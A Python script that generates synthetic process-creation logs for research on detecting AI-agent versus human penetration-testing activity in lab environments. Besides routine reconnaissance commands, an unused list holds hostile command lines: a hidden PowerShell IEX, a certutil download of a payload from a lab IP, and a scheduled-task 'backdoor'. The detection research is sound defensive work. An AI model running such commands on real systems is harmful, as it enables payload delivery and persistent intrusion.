"""
Generate synthetic process-creation log data for AI agent detection analysis.

This script produces two CSV files:
  - synthetic_agent_logs.csv: simulated AI agent command execution patterns
  - synthetic_human_logs.csv: simulated human operator command execution patterns

ALL DATA IS SYNTHETIC. No real telemetry is included.

Usage:
    python generate_synthetic_data.py [--output-dir OUTPUT_DIR]
"""

import argparse
import csv
import os
import random
import uuid
from datetime import datetime, timedelta


DISCOVERY_COMMANDS_WINDOWS = [
    ("whoami.exe", "whoami /all"),
    ("ipconfig.exe", "ipconfig /all"),
    ("systeminfo.exe", "systeminfo"),
    ("net.exe", "net user"),
    ("net.exe", "net localgroup administrators"),
    ("net.exe", "net share"),
    ("net.exe", "net view"),
    ("hostname.exe", "hostname"),
    ("tasklist.exe", "tasklist /v"),
    ("netstat.exe", "netstat -ano"),
    ("arp.exe", "arp -a"),
    ("route.exe", "route print"),
    ("nslookup.exe", "nslookup lab-dc01"),
    ("nltest.exe", "nltest /dclist:"),
    ("quser.exe", "quser"),
]

EXPLOITATION_COMMANDS = [
    ("powershell.exe", "powershell -nop -w hidden -c IEX(something)"),
    ("certutil.exe", "certutil -urlcache -split -f http://10.0.2.100/payload.exe"),
    ("schtasks.exe", "schtasks /create /tn backdoor /tr payload.exe /sc onlogon"),
]

DISCOVERY_COMMANDS_LINUX = [
    ("id", "id"),
    ("whoami", "whoami"),
    ("uname", "uname -a"),
    ("hostname", "hostname"),
    ("ifconfig", "ifconfig"),
    ("ip", "ip addr"),
    ("ss", "ss -tlnp"),
    ("cat", "cat /etc/passwd"),
    ("cat", "cat /etc/os-release"),
    ("ps", "ps aux"),
    ("df", "df -h"),
    ("mount", "mount"),
    ("env", "env"),
    ("find", "find / -perm -4000 -type f 2>/dev/null"),
    ("last", "last"),
]


def generate_session_id() -> str:
    return str(uuid.uuid4())[:8]


def generate_agent_session(
    base_time: datetime, session_id: str, device_name: str, user_name: str, parent_pid: int, platform: str = "windows"
) -> list[dict[str, object]]:
    """
    Generate process-creation events simulating an AI agent.

    Agent characteristics:
    - Very short inter-command intervals (100-800ms)
    - Low variance in timing
    - Systematic enumeration (runs many commands)
    - Deep process trees (python -> shell -> tool)
    """
    events = []
    current_time = base_time

    commands = (
        DISCOVERY_COMMANDS_WINDOWS if platform == "windows" else DISCOVERY_COMMANDS_LINUX
    )

    # Agent runs most or all discovery commands in rapid succession
    selected_commands = random.sample(commands, min(len(commands), random.randint(10, 15)))

    for image, cmdline in selected_commands:
        # Agent intervals: 100-800ms with low variance
        interval_ms = random.gauss(350, 80)
        interval_ms = max(100, min(800, interval_ms))
        current_time += timedelta(milliseconds=interval_ms)

        parent_image = (
            "C:\\Python311\\python.exe" if platform == "windows" else "/usr/bin/python3"
        )
        parent_cmdline = "python.exe -m pentagi.agent --target lab-victim-01"

        if platform == "windows":
            full_image = f"C:\\Windows\\System32\\{image}"
        else:
            full_image = f"/usr/bin/{image}"

        events.append(
            {
                "Timestamp": current_time.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
                "EventType": "ProcessCreate",
                "DeviceName": device_name,
                "UserName": user_name,
                "ProcessId": random.randint(5000, 65000),
                "ParentProcessId": parent_pid,
                "Image": full_image,
                "CommandLine": cmdline,
                "ParentImage": parent_image,
                "ParentCommandLine": parent_cmdline,
                "SessionId": session_id,
                "SessionType": "agent",
                "Platform": platform,
            }
        )

    return events


def generate_human_session(
    base_time: datetime, session_id: str, device_name: str, user_name: str, parent_pid: int, platform: str = "windows"
) -> list[dict[str, object]]:
    """
    Generate process-creation events simulating a human operator.

    Human characteristics:
    - Longer inter-command intervals (2-30 seconds)
    - High variance in timing (reading output, thinking)
    - Fewer commands (selective enumeration)
    - Occasional pauses (checking notes, switching tools)
    """
    events = []
    current_time = base_time

    commands = (
        DISCOVERY_COMMANDS_WINDOWS if platform == "windows" else DISCOVERY_COMMANDS_LINUX
    )

    # Human runs fewer commands, picks selectively
    selected_commands = random.sample(commands, random.randint(4, 8))

    for image, cmdline in selected_commands:
        # Human intervals: 2-30 seconds with high variance
        interval_ms = random.gauss(8000, 5000)
        interval_ms = max(1500, min(45000, interval_ms))

        # Occasional longer pauses (reading output, thinking)
        if random.random() < 0.2:
            interval_ms += random.uniform(10000, 30000)

        current_time += timedelta(milliseconds=interval_ms)

        parent_image = (
            "C:\\Windows\\System32\\cmd.exe" if platform == "windows" else "/bin/bash"
        )
        parent_cmdline = "cmd.exe" if platform == "windows" else "/bin/bash"

        if platform == "windows":
            full_image = f"C:\\Windows\\System32\\{image}"
        else:
            full_image = f"/usr/bin/{image}"

        events.append(
            {
                "Timestamp": current_time.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
                "EventType": "ProcessCreate",
                "DeviceName": device_name,
                "UserName": user_name,
                "ProcessId": random.randint(5000, 65000),
                "ParentProcessId": parent_pid,
                "Image": full_image,
                "CommandLine": cmdline,
                "ParentImage": parent_image,
                "ParentCommandLine": parent_cmdline,
                "SessionId": session_id,
                "SessionType": "human",
                "Platform": platform,
            }
        )

    return events


def generate_dataset(output_dir: str) -> str:
    """Generate the full synthetic dataset."""
    os.makedirs(output_dir, exist_ok=True)

    all_events = []
    base_time = datetime(2024, 11, 15, 10, 0, 0)

    # Generate 5 agent sessions (Windows)
    for i in range(5):
        session_time = base_time + timedelta(minutes=i * 15)
        events = generate_agent_session(
            base_time=session_time,
            session_id=generate_session_id(),
            device_name="LAB-VICTIM-WIN01",
            user_name="lab-operator",
            parent_pid=random.randint(1000, 4000),
            platform="windows",
        )
        all_events.extend(events)

    # Generate 5 human sessions (Windows)
    for i in range(5):
        session_time = base_time + timedelta(minutes=i * 15 + 5)
        events = generate_human_session(
            base_time=session_time,
            session_id=generate_session_id(),
            device_name="LAB-VICTIM-WIN01",
            user_name="lab-pentester",
            parent_pid=random.randint(1000, 4000),
            platform="windows",
        )
        all_events.extend(events)

    # Generate 3 agent sessions (Linux)
    for i in range(3):
        session_time = base_time + timedelta(hours=1, minutes=i * 15)
        events = generate_agent_session(
            base_time=session_time,
            session_id=generate_session_id(),
            device_name="lab-victim-linux01",
            user_name="lab-operator",
            parent_pid=random.randint(1000, 4000),
            platform="linux",
        )
        all_events.extend(events)

    # Generate 3 human sessions (Linux)
    for i in range(3):
        session_time = base_time + timedelta(hours=1, minutes=i * 15 + 5)
        events = generate_human_session(
            base_time=session_time,
            session_id=generate_session_id(),
            device_name="lab-victim-linux01",
            user_name="lab-pentester",
            parent_pid=random.randint(1000, 4000),
            platform="linux",
        )
        all_events.extend(events)

    # Sort by timestamp
    all_events.sort(key=lambda e: e["Timestamp"])

    # Write combined CSV
    csv_path = os.path.join(output_dir, "synthetic_process_logs.csv")
    fieldnames = [
        "Timestamp",
        "EventType",
        "DeviceName",
        "UserName",
        "ProcessId",
        "ParentProcessId",
        "Image",
        "CommandLine",
        "ParentImage",
        "ParentCommandLine",
        "SessionId",
        "SessionType",
        "Platform",
    ]

    with open(csv_path, "w", newline="") as f:
        writer = csv.DictWriter(f, fieldnames=fieldnames)
        writer.writeheader()
        writer.writerows(all_events)

    print(f"[SYNTHETIC DATA] Generated {len(all_events)} events -> {csv_path}")
    print(f"  Agent sessions: 8 (5 Windows, 3 Linux)")
    print(f"  Human sessions: 8 (5 Windows, 3 Linux)")
    return csv_path


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Generate synthetic process-creation logs for agent detection research",
        epilog="""examples:
  python analysis/generate_synthetic_data.py                       Default output to analysis/data/
  python analysis/generate_synthetic_data.py --output-dir ./data   Custom output directory""",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument(
        "--output-dir",
        default=os.path.join(os.path.dirname(__file__), "data"),
        help="Output directory for generated CSV files",
    )
    args = parser.parse_args()
    generate_dataset(args.output_dir)
